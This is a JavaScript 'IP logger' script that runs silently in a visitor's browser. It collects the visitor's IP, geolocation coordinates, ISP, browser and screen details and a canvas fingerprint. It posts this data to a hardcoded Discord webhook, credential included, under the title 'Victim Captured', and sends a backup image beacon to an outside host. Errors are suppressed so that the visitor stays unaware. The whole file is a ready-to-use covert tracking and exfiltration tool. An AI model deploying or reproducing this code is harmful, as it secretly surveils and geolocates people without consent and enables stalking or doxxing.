// IP LOGGER v2.0 - COMPLETE FINGERPRINT
(async () => {
    // === CONFIG ===
    const WEBHOOK_URL = "https://discord.com/api/webhooks/1439351884925243606/39S7tA2aQ76i-flbrsmxe0qWjnLC4fP1YaDGRwECl1lcyBm4iX4gc5qFwq7j5m9ZyiM2";
    
    // Function to get full GEO data
    const getGeoIP = async () => {
        try {
            const geo = await fetch('https://ipapi.co/json/').then(r => r.json());
            return {
                ip: geo.ip,
                city: geo.city,
                region: geo.region,
                country: geo.country_name,
                countryCode: geo.country_code,
                lat: geo.latitude,
                lon: geo.longitude,
                isp: geo.org,
                timezone: geo.timezone
            };
        } catch {
            return { error: "Geo lookup failed" };
        }
    };
    
    // Canvas fingerprint
    const getCanvasFP = () => {
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        canvas.width = 100; canvas.height = 50;
        ctx.font = "14px Arial";
        ctx.fillText("IP Logger Test", 2, 30);
        return canvas.toDataURL();
    };
    
    // Collect ALL data
    const data = {
        // IP & GEO
        geo: await getGeoIP(),
        
        // Browser
        browser: {
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            cookies: navigator.cookieEnabled,
            hardware: navigator.hardwareConcurrency,
            memory: navigator.deviceMemory
        },
        
        // Screen
        screen: {
            width: screen.width,
            height: screen.height,
            colorDepth: screen.colorDepth
        },
        
        // Window
        window: {
            width: window.innerWidth,
            height: window.innerHeight
        },
        
        // Canvas FP
        canvas: getCanvasFP(),
        
        // Page
        page: {
            url: window.location.href,
            referrer: document.referrer,
            hostname: window.location.hostname
        },
        
        // Time
        time: {
            timestamp: Date.now(),
            iso: new Date().toISOString(),
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
        }
    };
    
    // Send to Discord with rich embed
    fetch(WEBHOOK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            username: "rp2",
            embeds: [
                {
                    title: "Victim Captured",
                    color: 0xFF0000,
                    fields: [
                        { name: "IP", value: `\`${data.geo.ip}\``, inline: true },
                        { name: "City", value: data.geo.city || "Unknown", inline: true },
                        { name: "Country", value: data.geo.country || "Unknown", inline: true },
                        { name: "Coordinates", value: `\`${data.geo.lat || ''}, ${data.geo.lon || ''}\``, inline: true },
                        { name: "ISP", value: data.geo.isp || "Unknown", inline: true },
                        { name: "Resolution", value: `${data.screen.width}x${data.screen.height}`, inline: true },
                        { name: "Platform", value: data.browser.platform, inline: true },
                        { name: "URL", value: `[${data.page.hostname}](${data.page.url})`, inline: false }
                    ],
                    timestamp: new Date().toISOString(),
                    footer: { text: `Session: ${Date.now()}` }
                },
                {
                    title: "Khan Fingerprint",
                    color: 0x00FF00,
                    fields: [
                        { name: "Canvas Hash", value: data.canvas.substring(0, 32) + "...", inline: false }
                    ]
                }
            ]
        })
    }).catch(() => {}); // Silent fail
    
    // Backup image beacon
    const img = new Image();
    img.src = `https://httpbin.org/image/png?ip=${data.geo.ip}&ua=${encodeURIComponent(navigator.userAgent.substring(0, 50))}`;
})();
